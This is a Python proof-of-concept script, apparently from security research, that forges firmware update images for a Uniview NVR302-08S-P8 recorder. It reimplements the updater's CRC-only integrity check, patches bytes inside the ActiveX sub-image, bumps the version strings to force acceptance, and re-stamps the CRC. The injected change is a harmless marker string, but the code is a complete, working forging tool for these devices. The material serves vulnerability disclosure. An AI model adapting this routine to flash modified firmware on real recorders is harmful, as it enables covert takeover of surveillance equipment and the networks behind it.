#!/usr/bin/env python3
"""B11-21 (Uniview NVR302-08S-P8, NVR301_302P_W_General-B3211.31.46.211227) image forger.

Reverses the only integrity gate of the vendor updater /usr/bin/update:
  * file CRC  : CRC-32/MPEG-2 (poly 0x04C11DB7, init 0xFFFFFFFF, not reflected,
                no final XOR) over Program.bin[0x1000:]            (update.c @0x3b0c8)
  * the value is stored as a DECIMAL STRING in the 0x1000-byte header
    ("GNVRV300R002B11D031SP46$ENVR$B3231P46$<crc>$NVR-B3211.31.46$"), which is
    itself outside the covered range                                 (update.c @0x17510)
No signature, HMAC or public key is involved, so anyone can re-stamp a
modified image, and can also edit the version strings freely.

What the forged image changes (nothing else):
  * 38 bytes of the web ActiveX control stored in the sub-image activex.img
    (Program.bin file offset 32547422, flashed to 0x01540000):
        UTF-16 "Surveillance Viewer" -> "UNIVIEW-B11-21-POC!"
  * version strings in the header (Inner/Pub/New) raised from ...46 to ...99 so
    that the updater sees a "newer" release than the installed one
  * the header CRC field, recomputed with the algorithm above

usage: python3 -I forge_b11_21.py <original Program.bin> <work dir>
"""
import hashlib
import json
import struct
import sys
from pathlib import Path

POLY = 0x04C11DB7
TBL = []
for i in range(256):
    c = i << 24
    for _ in range(8):
        c = ((c << 1) ^ POLY) & 0xFFFFFFFF if c & 0x80000000 else (c << 1) & 0xFFFFFFFF
    TBL.append(c)

HDR_OFF = 0x25                       # decimal CRC field inside the 0x1000-byte header
OLD = 'Surveillance Viewer'.encode('utf-16le')
NEW = 'UNIVIEW-B11-21-POC!'.encode('utf-16le')


def update_crc(data):
    """Byte-for-byte port of update.c sub_3b0c8/sub_3b030 (lseek 4096, then crc32 update)."""
    crc = 0xFFFFFFFF
    tab = TBL
    for b in memoryview(data)[0x1000:]:
        crc = tab[((crc >> 24) ^ b) & 0xFF] ^ ((crc << 8) & 0xFFFFFFFF)
    return crc


def header(data):
    return data[:0x100].split(b'\0')[0].decode().split('$')


def yaffs_files(buf):
    """Return {name: [(page_index, chunk_id, n)]} for a raw 2K+64 YAFFS2 dump."""
    heads, chunks = {}, {}
    for k in range(0, len(buf), 2112):
        seq, obj, chunk, n = struct.unpack_from('<4I', buf, k + 2050)
        if seq == 0xFFFFFFFF:
            continue
        if chunk == 0:
            heads[obj] = buf[k:k + 512]
        else:
            chunks.setdefault(obj, []).append((k // 2112, chunk, n))
    out = {}
    for obj, h in heads.items():
        typ, _parent = struct.unpack_from('<II', h)
        if typ == 1 and obj in chunks:
            out[h[10:266].split(b'\0')[0].decode()] = sorted(chunks[obj], key=lambda t: t[1])
    return out


def main():
    src, work = Path(sys.argv[1]), Path(sys.argv[2])
    work.mkdir(parents=True, exist_ok=True)
    orig = src.read_bytes()
    d = bytearray(orig)

    f = header(orig)
    head_crc = int(f[3])
    calc = update_crc(orig)
    assert calc == head_crc, (calc, head_crc)

    count = struct.unpack_from('<I', d, 2048)[0]
    table = {}
    for i in range(count):
        raw, size, offset, flash, _ = struct.unpack_from('<128sIIII', d, 2052 + i * 144)
        table[raw.split(b'\0')[0].decode()] = (size, offset, flash)
    size, offset, flash = table['activex.img']

    pos, target = 0, None
    for page, chunk, n in yaffs_files(orig[offset:offset + size])['Surveillance.exe']:
        if target is None and pos <= 0xD3A8 < pos + n:
            target = (page, chunk, 0xD3A8 - pos)
        pos += n
    assert target, 'patch offset not found'
    page, chunk, in_page = target
    abs_off = offset + page * 2112 + in_page
    assert d[abs_off:abs_off + len(OLD)] == OLD
    d[abs_off:abs_off + len(NEW)] = NEW

    def with_header(base, fields, crc):
        g = bytearray(base)
        h = '$'.join(fields[:3] + ['%010u' % crc] + fields[4:]).encode() + b'\0'
        g[0:len(orig[:0x100].split(b'\0')[0]) + 1] = b'\0' * (len(orig[:0x100].split(b'\0')[0]) + 1)
        g[0:len(h)] = h
        return g

    new = list(f)
    new[0] = new[0][:-2] + '99'            # InnerVersion  GNVRV300R002B11D031SP46 -> ...SP99
    new[2] = new[2][:-2] + '99'            # PubVersion    B3231P46 -> B3231P99
    new[4] = new[4][:-2] + '99'            # NewVersion    NVR-B3211.31.46 -> NVR-B3211.31.99
    crc_d = update_crc(d)                          # CRC of the tampered payload
    forged = with_header(d, new, crc_d)            # D: tampered payload + recomputed CRC
    assert forged[0x1000:] == d[0x1000:] and header(forged)[3] == '%010u' % crc_d

    (work / 'Program.forged.bin').write_bytes(forged)
    (work / 'hdr_new.bin').write_bytes(forged[:64])
    old = list(f)                              # version strings lowered (downgrade test)
    old[0], old[2], old[4] = (x[:-2] + '45' for x in (f[0], f[2], f[4]))
    (work / 'hdr_stale.bin').write_bytes(with_header(orig, new, head_crc)[:64])
    (work / 'hdr_old.bin').write_bytes(with_header(orig, old, head_crc)[:64])
    (work / 'patch.bin').write_bytes(NEW)

    def md5(b):
        return hashlib.md5(b).hexdigest()

    diff = [i for i in range(len(orig)) if orig[i] != forged[i]]
    info = {
        'original_sha256': hashlib.sha256(orig).hexdigest(),
        'size': len(d),
        'header_original': '$'.join(f), 'header_forged': '$'.join(header(forged)),
        'crc_field_offset': HDR_OFF, 'crc_original': '%u' % head_crc,
        'crc_forged': '%u' % crc_d,
        'activex_img': {'file_offset': offset, 'size': size, 'flash_offset': flash and hex(flash)},
        'payload_patch': {'file_offset': abs_off, 'bytes': len(NEW),
                          'old': OLD.decode('utf-16le'), 'new': NEW.decode('utf-16le')},
        'bytes_changed_vs_original': len(diff),
        'md5': {'A_original': md5(orig),
                'B_orig_payload+bumped_header': md5(with_header(orig, new, head_crc)),
                'C_tampered+stale_crc': md5(with_header(d, new, head_crc)),
                'D_forged': md5(forged),
                'A2_orig_payload+lowered_header': md5(with_header(orig, old, head_crc))},
        'md5_note': 'B and C differ only in the 38 payload bytes; both carry the stale CRC',
        'recheck': 'CRC(original) == header field: %s; CRC(tampered payload) == forged field: %s'
                  % (calc == head_crc, crc_d == int(header(forged)[3])),
    }
    assert info['md5']['B_orig_payload+bumped_header'] != info['md5']['C_tampered+stale_crc']
    (work / 'forge.json').write_text(json.dumps(info, indent=1) + '\n')
    print(json.dumps(info, indent=1))


if __name__ == '__main__':
    main()
